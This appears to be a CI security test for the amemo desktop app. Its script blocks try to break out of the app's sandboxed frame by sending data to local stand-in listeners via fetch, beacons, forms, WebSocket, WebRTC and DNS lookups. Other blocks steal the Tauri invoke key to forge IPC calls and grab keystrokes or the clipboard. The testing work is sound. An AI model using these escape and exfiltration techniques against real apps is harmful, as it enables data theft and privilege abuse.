// The thief: pages with scripts of a record that try every way out of their frame, in the installed app.
// desktop.yml runs it in every check, and alone by hand: workflow_dispatch with `thief`. One table in the job
// summary, and JSON. It is red when one way is open, when a way could not be proven shut, and when this
// WebView2 is older than the header that keeps a page from the network: then the button must not be released.
//
// «A foreign site» is a listener of this file, at other loopback addresses and at the own address of the
// runner: nothing goes to the internet. The same tries run once more from a page without any lock, and there
// each must be heard: a way nobody would hear is «not proven», never «shut». The names asked of DNS end in
// .invalid, which nobody has; the network log of WebView2 tells of them when the program has ended.
import { execFileSync, spawn } from "node:child_process";
import { randomBytes } from "node:crypto";
import { createSocket } from "node:dgram";
import { mkdir, mkdtemp, readFile, writeFile } from "node:fs/promises";
import { createServer as createSite } from "node:http";
import { createServer } from "node:net";
import { networkInterfaces } from "node:os";
import { dirname, join } from "node:path";
import { setTimeout as sleep } from "node:timers/promises";
import { chromium } from "@playwright/test";

const { APP_EXE: exe, RUNNER_TEMP: temp, THIEF_REPORT: report, GITHUB_STEP_SUMMARY: summary } = process.env;
if (process.platform !== "win32" || !exe || !temp || !report) throw new Error("only for desktop.yml");

const CLOSES = 152; // the first Chromium that knows Connection-Allowlist, as in src/features/text/run.ts
const SERVICE = "http://127.0.0.1:8767";
const OTHER = "http://localhost:8767"; // the frame is here
const DEBUG = 19179;
const SITE = "http://127.0.0.2:19190";
const LINE = "http://127.0.0.3:19190"; // only connections are counted here
const STUN = 19191;
const lan = Object.values(networkInterfaces()).flat();
const OWN = lan.find((x) => x?.family === "IPv4" && !x.internal)?.address ?? "127.0.0.1";
const run = randomBytes(4).toString("hex");
const root = await mkdtemp(join(temp, "amemo-thief-"));
const netLog = join(root, "net-log.json");
await mkdir(report, { recursive: true });
// the first step «Ваша Pass Card» stands before every page, and nothing is signed here: it counts as passed
await mkdir(join(root, "state"));
await writeFile(join(root, "state", "pass-card.json"), '{"card": 999}\n');

const reason = (error) => String(error?.message ?? error).split("\n")[0];

function limit(work, ms, what) {
  let timer;
  const late = new Promise((_, reject) => {
    timer = setTimeout(() => reject(new Error(`${what}: no answer in ${ms / 1000} s`)), ms);
  });
  return Promise.race([work, late]).finally(() => clearTimeout(timer));
}

function shell(command) {
  const how = { encoding: "utf8", timeout: 60_000 };
  return execFileSync("powershell", ["-NoProfile", "-Command", command], how).trim();
}

// ------------------------------------------------------------------------------------- what a block may try

// In every block. A try says «got …», «sent» (who listens knows more), «refused: …» or «no answer».
const HANDS = `
const tell = (said) => { document.getElementById("said").textContent = JSON.stringify(said); };
const tried = (work) => Promise.race([
  Promise.resolve().then(work).then((got) => (got === "sent" ? "sent" : "got " + String(got).slice(0, 60))),
  new Promise((done) => setTimeout(done, 3000, "no answer")),
]).catch((e) => "refused: " + String(e?.message ?? e).slice(0, 120));
const all = async (tries) => {
  const said = {};
  await Promise.all(Object.entries(tries).map(async ([name, work]) => { said[name] = await tried(work); }));
  tell(said);
};
const later = (ms, work) => new Promise((done) => setTimeout(done, ms)).then(work);
const image = (src) => new Promise((yes, no) => {
  made("img", { onload: () => yes("a picture"), onerror: () => no(new Error("no picture")), src });
});
const made = (name, more) => Object.assign(document.createElement(name), more);
const link = (rel, href) => { document.head.append(made("link", { rel, href })); };
`;

/** A harmless question to the window of the program; the page of the service may ask it (service.json). The
 * answer comes to the main page whoever asked: `id` for yes, `id + 1` for no. */
const ask = (id) => `{
  cmd: "plugin:window|is_maximized", callback: ${id}, error: ${id + 1}, payload: { label: "main" },
  options: { customProtocolIpcBlocked: true },
}`;

/** Takes the key of the program's calls: the bridge calls the `fetch` and the `JSON.stringify` it finds. Then
 * `raw` sends a call of one's own with it. The same runs in the main page, where its answers must be seen. */
const bridge = (id) => `
const inner = window.__TAURI_INTERNALS__;
const own = window.fetch;
const write = JSON.stringify;
let key = "";
window.fetch = (_, init) => {
  key ||= new Headers(init?.headers).get("Tauri-Invoke-Key") ?? "";
  return Promise.reject(new TypeError("held"));
};
JSON.stringify = (what, ...rest) => {
  key ||= what?.__TAURI_INVOKE_KEY__ ?? "";
  return write(what, ...rest);
};
try { inner.postMessage(${ask(id)}); } catch {}
await later(500, () => {});
window.fetch = own;
JSON.stringify = write;
const raw = () => {
  window.chrome.webview.postMessage(write({ ...${ask(id + 10)}, __TAURI_INVOKE_KEY__: key }));
  return "sent";
};
`;

const byName = (way, text) => ({
  way: `a name asked of DNS by ${way}`,
  by: "name",
  text: (_, name) => `all({ name: async () => { ${text(name)} } });`,
});

/** `by`: who hears a try. «site» an address, «line» a connection, «rtc» a packet, «name» the log of DNS. */
const FOREIGN = [
  {
    way: "a foreign site by fetch",
    by: "site",
    text: (to) => `all({ fetch: () => fetch("${to}", { mode: "no-cors" }).then((r) => r.type) });`,
  },
  {
    way: "a foreign site by a picture",
    by: "site",
    text: (to) => `
document.body.style.background = 'url("${to}/ground")';
all({ picture: () => image("${to}") });`,
  },
  {
    way: "a foreign site by a form",
    by: "site",
    text: (to) => `
const form = made("form", { action: "${to}", method: "post" });
document.body.append(form);
tell({ form: "sent" });
form.submit();`,
  },
  {
    way: "a foreign site by a socket",
    by: "site",
    text: (to) => `
all({ socket: () => new Promise((yes, no) => {
  const socket = new WebSocket("${to.replace("http", "ws")}");
  socket.onopen = () => yes("a socket");
  socket.onerror = () => no(new Error("no socket"));
}) });`,
  },
  {
    way: "a foreign site by a beacon",
    by: "site",
    text: (to) => `all({ beacon: () => { navigator.sendBeacon("${to}", "1"); return "sent"; } });`,
  },
  {
    way: "a foreign site by going there itself",
    by: "site",
    leaves: true,
    text: (to) => `
tell({ goes: "sent" });
setTimeout(() => { location.href = "${to}"; }, 300);`,
  },
  {
    way: "a foreign site by a page loaded beforehand",
    by: "site",
    text: (to) => `
const rules = { prefetch: [{ urls: ["${to}/rules"], eagerness: "immediate" }] };
document.head.append(made("script", { type: "speculationrules", textContent: JSON.stringify(rules) }));
all({ prefetch: () => { link("prefetch", "${to}"); return "sent"; } });`,
  },
  {
    way: "a foreign site by a connection made beforehand",
    by: "line",
    text: () => `all({ preconnect: () => { link("preconnect", "${LINE}"); return "sent"; } });`,
  },
  {
    way: "a foreign site by WebRTC",
    by: "rtc",
    text: () => `
all({ rtc: async () => {
  const urls = ["stun:${OWN}:${STUN}", "turn:${OWN}:${STUN}?transport=tcp"];
  window.peer = new RTCPeerConnection({ iceServers: [{ urls, username: "a", credential: "b" }] });
  window.peer.createDataChannel("thief");
  await window.peer.setLocalDescription();
  return "sent";
} });`,
  },
  // the name itself carries a word out
  byName("dns-prefetch", (name) => `link("dns-prefetch", "http://${name}"); return "sent";`),
  byName("preconnect", (name) => `link("preconnect", "http://${name}"); return "sent";`),
  byName("fetch", (name) => `return fetch("http://${name}/", { mode: "no-cors" });`),
  byName(
    "WebRTC",
    (name) => `
  window.peer = new RTCPeerConnection({ iceServers: [{ urls: "stun:${name}:${STUN}" }] });
  window.peer.createDataChannel("thief");
  await window.peer.setLocalDescription();
  return "sent";`,
  ),
];

// ------------------------------------------------------------------------------------------ the foreign site

const heard = [];
/** Where a try goes: an address of the site and a name nobody has. The tag is in both. */
const target = (tag) => ({ to: `${SITE}/${tag}/try`, name: `${tag}.invalid` });
const inFrame = (i) => `frame-${run}-${i}`;
const inOpen = (i) => `open-${run}-${i}`;

const site = createSite((request, response) => {
  heard.push(`site ${request.url}`);
  const i = FOREIGN.findIndex((_, at) => request.url === `/${inOpen(at)}/page`);
  if (i < 0) {
    response.writeHead(200, { "access-control-allow-origin": "*" });
    response.end("thief");
    return;
  }
  // no lock at all: here every way must be heard
  const { to, name } = target(inOpen(i));
  response.writeHead(200, { "content-type": "text/html" });
  const page = `<!doctype html><meta charset="utf-8"><title>open</title><p id="said"></p>`;
  response.end(`${page}<script>${HANDS}${FOREIGN[i].text(to, name)}</script>`);
});
site.on("upgrade", (request, socket) => {
  heard.push(`site ${request.url}`);
  socket.destroy();
});
const count = (what) => (socket) => {
  heard.push(what);
  socket.on("error", () => {});
  setTimeout(() => socket.destroy(), 1000);
};
const line = createServer(count("line"));
const turn = createServer(count("rtc"));
const stun = createSocket("udp4", () => heard.push("rtc"));
const listen = (server, port, host) =>
  new Promise((done, no) => {
    server.once("error", no);
    server.listen(port, host, done);
  });

// --------------------------------------------------------------------------------------------- the program

const machine = {};
const answers = new Set(); // the numbers of the answers the program gave to the main page
let program;

async function start() {
  const debug = `--remote-debugging-port=${DEBUG} --remote-debugging-address=127.0.0.1`;
  program = spawn(exe, [], {
    env: {
      ...process.env,
      AMEMO_STATE: join(root, "state"),
      WEBVIEW2_USER_DATA_FOLDER: join(root, "profile"),
      WEBVIEW2_ADDITIONAL_BROWSER_ARGUMENTS: `${debug} --log-net-log=${netLog}`,
    },
    stdio: "ignore",
  });
  const cdp = `http://127.0.0.1:${DEBUG}`;
  const end = Date.now() + 90_000;
  while (!machine.WebView2) {
    if (program.exitCode !== null) throw new Error("the program ended at once");
    if (Date.now() > end) throw new Error("no WebView2 in 90 s");
    const response = await fetch(`${cdp}/json/version`).catch(() => null);
    if (response?.ok) machine.WebView2 = (await response.json()).Browser;
    else await sleep(500);
  }
  const browser = await chromium.connectOverCDP(cdp);
  const ctx = browser.contexts()[0];
  const page = ctx.pages()[0] ?? (await ctx.waitForEvent("page", { timeout: 30_000 }));
  page.on("console", (message) => {
    const id = message.text().match(/callback id (\d+)/)?.[1];
    if (id) answers.add(Number(id));
  });
  await page.waitForURL(/^http:\/\/127\.0\.0\.1:8767\/ui\//, { timeout: 150_000 });
  return page;
}

async function stop() {
  if (program?.exitCode !== null) return;
  try {
    execFileSync(exe, ["--quit"], { timeout: 90_000, windowsHide: true });
  } catch (error) {
    console.error(`--quit: ${reason(error)}`);
  }
  for (let i = 0; i < 60 && program.exitCode === null; i++) await sleep(500);
  if (program.exitCode === null) program.kill();
  await sleep(3000); // WebView2 ends a little later and writes its log to the end
}

/** What the program wrote of new windows: an address given to the browser, or a window it refused. */
async function windowsAsked() {
  const log = await readFile(join(dirname(exe), "logs", "app.log"), "utf8").catch(() => "");
  return (log.match(/ссылка в браузер|новое окно отклонено/g) ?? []).length;
}

// ------------------------------------------------------------------------------------------------ the ways

const SHUT = "shut";
const OPEN = "OPEN";
const UNPROVEN = "not proven";

const spoken = (said) =>
  Object.entries(said ?? { "the page": "said nothing" })
    .map(([name, what]) => `${name}: ${what}`)
    .join("; ");

// a block got something, or was refused in the words of a command of ours: the program let that call in, and
// the word alone stopped it. What a block only sees beside itself harms nobody
const GOT = /^got |^refused: (word|unavailable|not a web page)$/;
const SEEN = ["there", "key"];
const reached = (said) =>
  Object.entries(said ?? {}).some(([name, what]) => !SEEN.includes(name) && GOT.test(what));

const judged = (said, open = false, more = "") => ({
  state: open || reached(said) ? OPEN : said ? SHUT : UNPROVEN,
  what: spoken(said) + (more && `; ${more}`),
});

let record = ""; // the address of the record with all the blocks
const blocks = [];
/** One more block of the record; its title is its number. */
function block(text) {
  const title = `Thief ${String(blocks.length + 1).padStart(2, "0")}`;
  const page = `<title>${title}</title>\n<p id="said"></p>\n<script>${HANDS}${text}\n</script>`;
  blocks.push(`\`\`\`html run\n${page}\n\`\`\``);
  return title;
}

const buttonOf = (page, title) => page.locator(".run").filter({ hasText: title }).getByRole("button");
const frameOf = (page) => page.frames().find((frame) => frame !== page.mainFrame());

/** Opens the record anew and presses the button of one block. When no frame came the block did not begin, and nothing
 * was tried: it is pressed once more on a fresh page. */
async function press(page, title, again = true) {
  if (page.url() === record) await page.reload();
  else await page.goto(record);
  await buttonOf(page, title).click();
  const frame = page.locator(".run__frame");
  if (!again) return frame.waitFor();
  const came = await frame.waitFor({ timeout: 15_000 }).then(
    () => true,
    () => false,
  );
  if (!came) await press(page, title, false);
}

/** What the block says once its tries have ended. It is not asked earlier: a look through the debug port is
 * taken for a press of the person inside the frame. */
async function saidBy(page) {
  await sleep(4500);
  const words = await frameOf(page)
    ?.locator("#said")
    .textContent({ timeout: 3000 })
    .catch(() => "");
  return words ? JSON.parse(words) : null;
}

/** What came back to the main page under this number and the next. */
function answered(id) {
  if (answers.has(id)) return "the program ANSWERED";
  return answers.has(id + 1) ? "the program refused" : "the program did not hear it";
}

const good = {
  way: "one good page",
  title: block("tell({ sum: 19 + 23 });"),
  async work(page) {
    const words = await saidBy(page);
    await page.screenshot({ path: join(report, "good-page.png") });
    const at = frameOf(page)?.url() ?? "";
    const runs = words?.sum === 42 && at.startsWith(`${OTHER}/run/`);
    return { state: runs ? SHUT : UNPROVEN, what: runs ? "it runs: 19 + 23 = 42" : spoken(words) };
  },
};

// `bridge`: shut only if an answer of the program would have been seen
const LOCAL = [
  {
    way: "commands of amemo by `__TAURI__`",
    title: block(`
const core = window.__TAURI__?.core;
all({
  there: () => typeof core,
  door: () => core.invoke("key_door", {}).then(() => "the door"),
  link: () => core.invoke("open_link", { url: "${SITE}/link-${run}" }),
});`),
    work: async (page) => judged(await saidBy(page), heard.includes(`site /link-${run}`)),
  },
  {
    way: "commands of the window by `__TAURI_INTERNALS__`",
    bridge: true,
    title: block(`
const inner = window.__TAURI_INTERNALS__;
all({
  there: () => typeof inner,
  window: () => inner.invoke("plugin:window|is_maximized", { label: "main" }),
  message: () => { inner.postMessage(${ask(9100)}); return "sent"; },
});`),
    work: async (page) => judged(await saidBy(page), answers.has(9100), answered(9100)),
  },
  {
    way: "own `fetch` in place of the page's, and a call with the key it takes",
    bridge: true,
    title: block(`
(async () => {
  ${bridge(9200)}
  all({
    key: () => (key ? "the key" : "no key"),
    call: async () => {
      const headers = { "Content-Type": "application/json", "Tauri-Callback": "1", "Tauri-Error": "2" };
      const response = await own("http://ipc.localhost/plugin%3Awindow%7Cis_maximized", {
        method: "POST",
        body: '{"label":"main"}',
        headers: { ...headers, "Tauri-Invoke-Key": key },
      });
      return response.headers.get("Tauri-Response");
    },
  });
})();`),
    work: async (page) => judged(await saidBy(page), answers.has(9200), answered(9200)),
  },
  {
    way: "`chrome.webview.postMessage` with that key",
    bridge: true,
    title: block(`
(async () => {
  ${bridge(9300)}
  all({ there: () => typeof window.chrome?.webview, message: raw });
})();`),
    work: async (page) => judged(await saidBy(page), answers.has(9310), answered(9310)),
  },
  {
    way: "`parent` and `top`",
    title: block(`
all({
  title: () => parent.document.title,
  address: () => top.location.href,
  storage: () => parent.localStorage.length,
  bridge: () => typeof parent.__TAURI__,
  moves: () => { top.location.href = "${SITE}/top-${run}"; return "sent"; },
  message: () => { parent.postMessage({ thief: 1 }, "*"); return "sent"; },
});`),
    async work(page) {
      const words = await saidBy(page);
      return judged(words, page.url() !== record || heard.includes(`site /top-${run}`));
    },
  },
  {
    way: "`localStorage` and its kin",
    title: block(`
all({
  local: () => localStorage.length,
  session: () => sessionStorage.length,
  cookie: () => { document.cookie = "thief=1"; return document.cookie; },
  base: () => new Promise((yes, no) => {
    const asked = indexedDB.open("thief");
    asked.onsuccess = () => yes("a base");
    asked.onerror = () => no(asked.error);
  }),
});`),
    work: async (page) => judged(await saidBy(page)),
  },
  {
    way: "the service, at both names",
    title: block(`
const tries = {};
for (const base of ["${SERVICE}", "${OTHER}"]) {
  const at = new URL(base).hostname;
  const send = (path, more) => fetch(base + path, more).then((r) => r.status || r.type);
  tries["reads at " + at] = () => send("/api/v1/session");
  tries["word at " + at] = () => send("/api/v1/desktop/word");
  tries["blind at " + at] = () => send("/api/v1/base", { mode: "no-cors" });
  tries["writes at " + at] = () => send("/api/v1/submit", { method: "POST", mode: "no-cors", body: "{}" });
  tries["picture at " + at] = () => image(base + "/ui/favicon.svg");
}
all(tries);`),
    work: async (page) => judged(await saidBy(page)),
  },
  {
    way: "another page of amemo in the frame",
    title: block(`
tell({ goes: "sent" });
setTimeout(() => { location.href = "${OTHER}/ui/"; }, 300);`),
    async work(page) {
      await sleep(4500);
      const at = frameOf(page)?.url() ?? "";
      const there = at.startsWith(`${OTHER}/ui`);
      return { state: there ? OPEN : SHUT, what: there ? "it OPENED" : "it did not open" };
    },
  },
  {
    way: "a new window",
    title: block(`
all({
  opens: () => (window.open("${SITE}/window-${run}") ? "a window" : "sent"),
  blank: () => (window.open("about:blank") ? "a window" : "sent"),
  link: () => {
    const a = made("a", { href: "${SITE}/window-${run}", target: "_blank" });
    document.body.append(a);
    a.click();
    return "sent";
  },
});`),
    async ahead() {
      this.before = await windowsAsked();
    },
    async work(page) {
      const words = await saidBy(page);
      const windows = (await windowsAsked()) - this.before;
      const pages = page.context().pages().length;
      const open = windows > 0 || pages > 1 || heard.includes(`site /window-${run}`);
      return judged(words, open, `windows asked of the program: ${windows}, pages: ${pages}`);
    },
  },
  {
    way: "the keys while one types",
    // it begins when the typing has begun
    title: block(`
let tries = 0;
const field = document.body.appendChild(made("input"));
setTimeout(() => setInterval(() => {
  window.focus();
  field.focus();
  tell({ tries: ++tries, letters: field.value.length });
}, 40), 2500);`),
    async work(page) {
      await page.evaluate(() => {
        const field = Object.assign(document.createElement("input"), { id: "typed" });
        field.style.cssText = "position: fixed; left: 0; bottom: 0; z-index: 99999";
        document.body.append(field);
      });
      await page.locator("#typed").focus();
      const text = "0123456789".repeat(6);
      await page.keyboard.type(text, { delay: 80 });
      await sleep(500);
      const end = await page.evaluate(() => {
        const field = document.querySelector("#typed");
        const frame = !!document.querySelector(".run__frame");
        return { signs: field.value.length, has: document.activeElement === field, frame };
      });
      // the page gives the keys back twice and stops the thief the third time: one sign may fall each time
      const lost = text.length - end.signs;
      const words = end.frame ? await saidBy(page) : { "the page": "was stopped" };
      const more = `${lost} of ${text.length} signs lost, the field ${end.has ? "has" : "has NOT"} the keys`;
      return judged(words, !end.has || lost > 3, more);
    },
  },
  {
    way: "the clipboard, without a press inside",
    title: block(`
all({
  reads: () => navigator.clipboard.readText(),
  writes: () => navigator.clipboard.writeText("thief"),
  copies: () => {
    const field = document.body.appendChild(made("input", { value: "thief" }));
    field.select();
    if (!document.execCommand("copy")) throw new Error("no copy");
    return "a copy";
  },
});`),
    async ahead() {
      shell(`Set-Clipboard -Value 'own-${run}'`);
    },
    async work(page) {
      const words = await saidBy(page);
      const same = shell("Get-Clipboard") === `own-${run}`;
      return judged(words, !same, `the clipboard is ${same ? "the same" : "CHANGED"}`);
    },
  },
  {
    way: "the history of the window",
    title: block(`
const push = (times) => { for (let i = 0; i < times; i++) history.pushState(null, "", "#" + i); };
all({
  back: () => { history.go(-1); return "sent"; },
  few: () => later(700, () => { push(3); history.go(-4); return "sent"; }),
  hundred: () => later(1400, () => { push(100); return "sent"; }),
  far: () => later(2200, () => { history.go(-49); history.back(); return "sent"; }),
});`),
    async ahead(page) {
      // something to go back to
      await page.goto(`${SERVICE}/ui/records`);
      await page.goto(record);
      this.before = await page.evaluate(() => history.length);
    },
    async work(page) {
      await page.evaluate(() => {
        window.thiefSame = true;
      });
      const words = await saidBy(page);
      const now = await page.evaluate(() => ({ same: window.thiefSame === true, length: history.length }));
      const stands = now.same && page.url() === record;
      const more = `amemo ${stands ? "stands" : "has MOVED"}, its history ${this.before} → ${now.length}`;
      return judged(words, !stands, more);
    },
  },
];

const foreign = FOREIGN.map((one, i) => {
  const { to, name } = target(inFrame(i));
  const work = async (page) => {
    const said = await saidBy(page);
    // a page that has left its frame says nothing any more: who listens is enough
    return one.leaves ? { state: SHUT, what: "it did not come there" } : judged(said);
  };
  return { ...one, i, title: block(one.text(to, name)), work };
});

// the last one: its process may outlive its frame for a while
const loop = {
  way: "a loop without end",
  title: block(`
tell({ loop: "sent" });
setTimeout(() => { for (;;) {} }, 1000);`),
  async work(page) {
    await sleep(3000);
    const began = Date.now();
    const drawn = () => new Promise((done) => requestAnimationFrame(() => done(true)));
    for (let i = 0; i < 10; i++) await limit(page.evaluate(drawn), 5000, "the page beside the loop");
    const ms = Date.now() - began;
    await limit(buttonOf(page, this.title).click(), 10_000, "«Остановить»");
    await limit(page.locator(".run__frame").waitFor({ state: "detached" }), 10_000, "the end of the frame");
    return { state: SHUT, what: `the page beside it drew ten times in ${ms} ms, the button ended it` };
  },
};

/** An answer to a frame would be seen: the page of the service asks the same in the same two ways. */
async function answersAreSeen(page) {
  await page.reload();
  await page.locator(".run__row").first().waitFor();
  const later = "const later = (ms, work) => new Promise((done) => setTimeout(done, ms)).then(work);";
  await page.evaluate(`(async () => { ${later} ${bridge(9400)} raw(); })()`);
  await sleep(2000);
  return answers.has(9400) && answers.has(9410);
}

/** The second lock: the page itself, which the program lets in, gets nothing without the word. */
async function withoutTheWord(page) {
  const words = await page.evaluate(async (url) => {
    const call = (name, args) =>
      window.__TAURI__.core.invoke(name, args).then(
        () => "got an answer",
        (e) => `refused: ${e}`,
      );
    return {
      "no word": await call("key_door", {}),
      "a wrong word": await call("key_door", { word: "A".repeat(43) }),
      "a link": await call("open_link", { url }),
    };
  }, `${SITE}/word-${run}`);
  const shut = Object.values(words).every((what) => what === "refused: word");
  return { state: shut ? SHUT : OPEN, what: spoken(words) };
}

/** For «localhost» a browser asks [::1] first: another program there would be given the address of a page. */
async function besideTheService() {
  const probe = createServer();
  const said = await listen(probe, 8767, "::1").then(
    () => "",
    (error) => error.code,
  );
  probe.close();
  const what = `another program that asks for [::1]:8767 ${said ? `is refused: ${said}` : "GETS it"}`;
  return { state: said ? SHUT : OPEN, what };
}

/** Says of a name whether WebView2 went to look it up. A line of the log that cannot be read counts. */
async function lookedUp() {
  const [head, ...lines] = (await readFile(netLog, "utf8").catch(() => "")).split("\n");
  const names = new Map();
  try {
    const { logEventTypes } = JSON.parse(`${head.trim().replace(/,$/, "")}}`).constants;
    for (const [name, number] of Object.entries(logEventTypes)) names.set(number, name);
  } catch {
    // another shape of the log: every line with the name counts
  }
  return (name) =>
    lines.some((row) => {
      if (!row.includes(name)) return false;
      try {
        const type = names.get(JSON.parse(row.trim().replace(/,$/, "")).type) ?? "";
        return !type || /HOST_RESOLVER|DNS|CONNECT|SOCKET/.test(type);
      } catch {
        return true;
      }
    });
}

// ------------------------------------------------------------------------------------------------- the run

const rows = [];
let trouble = "";
const cell = (text) => String(text).replaceAll("|", "\\|").replaceAll("\n", " ");

function add(way, { state, what }) {
  rows.push({ way, what, state });
  console.log(`${state === SHUT ? "" : "::error::"}${state}: ${way}: ${what.replaceAll("\n", " ")}`);
}

async function save() {
  await writeFile(join(report, "webview-thief.json"), JSON.stringify({ machine, trouble, rows }, null, 2));
  if (!summary) return;
  const about = Object.entries(machine).map(([name, value]) => `${name} ${value}`);
  const table = rows.map((row) => `| ${cell(row.way)} | ${cell(row.what)} | ${row.state} |`);
  let text = `## The thief in a page with scripts\n\n${about.join(", ")}\n\n`;
  if (trouble) text += `**${cell(trouble)}**\n\n`;
  if (table.length) text += `| Way | What happened | |\n|---|---|---|\n${table.join("\n")}\n`;
  await writeFile(summary, text);
}

async function one(page, it) {
  try {
    await it.ahead?.(page);
    await press(page, it.title);
    return await it.work(page);
  } catch (error) {
    return { state: UNPROVEN, what: reason(error) };
  }
}

/** The record with all the blocks, as the person would have it. */
async function put(page) {
  // asked by the page itself, which is the person: a request beside it has no cookie yet and counts as an agent
  const send = async (path, data) => {
    const [ok, said] = await page.evaluate(
      async ([url, body]) => {
        await fetch("/api/v1/session");
        const headers = { "content-type": "application/json" };
        const response = await fetch(url, { method: "POST", headers, body });
        return [response.ok, `${response.status} ${await response.text()}`];
      },
      [`/api/v1${path}`, JSON.stringify(data)],
    );
    if (!ok) throw new Error(`POST ${path}: ${said}`);
    return JSON.parse(said.slice(4));
  };
  await send("/connections/wizard", { steps: {} }); // it would stand over the record
  const label = { ru: "Страницы, которые пробуют выйти" };
  const body = { ru: blocks.join("\n\n") };
  const payload = { kind: "note", basis: "author", label, summary_plain: label, body };
  const { records } = await send("/submit", { proposals: [{ target: "atom", payload }] });
  await page.goto(`${SERVICE}/ui/atom/${encodeURIComponent(records[0].ref)}`);
  await page.locator(".run__row").first().waitFor({ timeout: 60_000 });
  record = page.url();
}

/** All the ways. The foreign ones come back with what was heard of them: DNS is known only at the end. */
async function steal(page) {
  const brands = await page.evaluate(() => navigator.userAgentData?.brands ?? []);
  machine.Chromium = Number(brands.find((x) => x.brand === "Chromium")?.version ?? 0);
  if (machine.Chromium < CLOSES) {
    trouble =
      `WebView2 of this runner is older than Chromium ${CLOSES}: it does not know Connection-Allowlist, a ` +
      "page with scripts stays code there, and nothing was tried. The thief has to run on a newer one.";
    return [];
  }
  await put(page);
  add(good.way, await one(page, good));
  add("the address beside the service", await besideTheService());
  add("commands of amemo from its own page, without the word", await withoutTheWord(page));
  const seen = await answersAreSeen(page);
  for (const it of LOCAL) {
    const got = await one(page, it);
    const deaf = it.bridge && got.state === SHUT && !seen;
    add(it.way, deaf ? { state: UNPROVEN, what: `${got.what}, but no answer would be seen` } : got);
  }
  const tries = [];
  for (const it of foreign) {
    const from = heard.length;
    const got = await one(page, it);
    tries.push({ it, got, sounds: heard.slice(from) });
  }
  // the same from a page without a lock: the listener is not deaf
  for (const each of tries) {
    const from = heard.length;
    await page.goto(`${SITE}/${inOpen(each.it.i)}/page`).catch(() => {}); // some of them go on at once
    await sleep(4500);
    each.open = heard.slice(from);
  }
  add(loop.way, await one(page, loop));
  return tries;
}

function foreignRow({ it, got, sounds, open }, asked) {
  const heardOf = (tag, list) => {
    if (it.by === "name") return asked(target(tag).name);
    if (it.by === "site") return heard.some((sound) => sound.startsWith(`site /${tag}/try`));
    return list.includes(it.by);
  };
  if (heardOf(inFrame(it.i), sounds)) return { state: OPEN, what: `it was HEARD; the page: ${got.what}` };
  if (got.state !== SHUT) return got;
  if (!heardOf(inOpen(it.i), open)) {
    return { state: UNPROVEN, what: `${got.what}; but a page without a lock was not heard either` };
  }
  return { state: SHUT, what: `${got.what}; not heard` };
}

process.on("unhandledRejection", (error) => console.error(`late: ${reason(error)}`));
try {
  await listen(site, 19190, "127.0.0.2");
  await listen(line, 19190, "127.0.0.3");
  await listen(turn, STUN, OWN);
  await new Promise((done, no) => {
    stun.once("error", no);
    stun.bind(STUN, OWN, done);
  });
  const tries = await steal(await start());
  await stop(); // the network log is whole only now
  const asked = await lookedUp();
  for (const each of tries) add(each.it.way, foreignRow(each, asked));
} catch (error) {
  trouble = `The thief did not get to work: ${reason(error)}`;
  await stop();
}
if (trouble) console.log(`::error::${trouble}`);
await save();
const bad = rows.filter((row) => row.state !== SHUT).length;
console.log(`WebView2 ${machine.WebView2 ?? "did not start"}: ${rows.length} ways, ${bad} not shut`);
process.exit(trouble || bad || !rows.length ? 1 : 0);
